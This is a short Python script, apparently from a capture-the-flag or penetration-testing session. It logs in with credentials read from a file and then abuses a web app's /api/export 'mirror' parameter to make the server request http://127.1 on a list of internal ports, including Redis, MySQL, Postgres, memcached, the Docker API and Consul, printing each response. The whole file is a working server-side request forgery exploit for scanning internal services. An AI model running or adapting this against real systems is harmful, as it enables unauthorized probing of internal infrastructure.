from h import S, txt
import json
s=S(); u,p=open("cred.txt").read().split(); s.post("/login",{"username":u,"password":p})
ports=[80,443,5000,5001,8000,8080,8081,3000,9000,9001,9090,8888,32200,4000,6000,7000,22,6379,3306,5432,11211,2375,8500]
for pt in ports:
    m2=f"http://127.1:{pt}/"
    st,hd,bd=s.req("POST","/api/export",json.dumps({"mirror":m2}),{"Content-Type":"application/json"})
    d=txt(bd)
    import re
    mm=re.search(r'"mirror_result":\{.*?\}', d)
    print(pt, mm.group(0) if mm else d[:200])
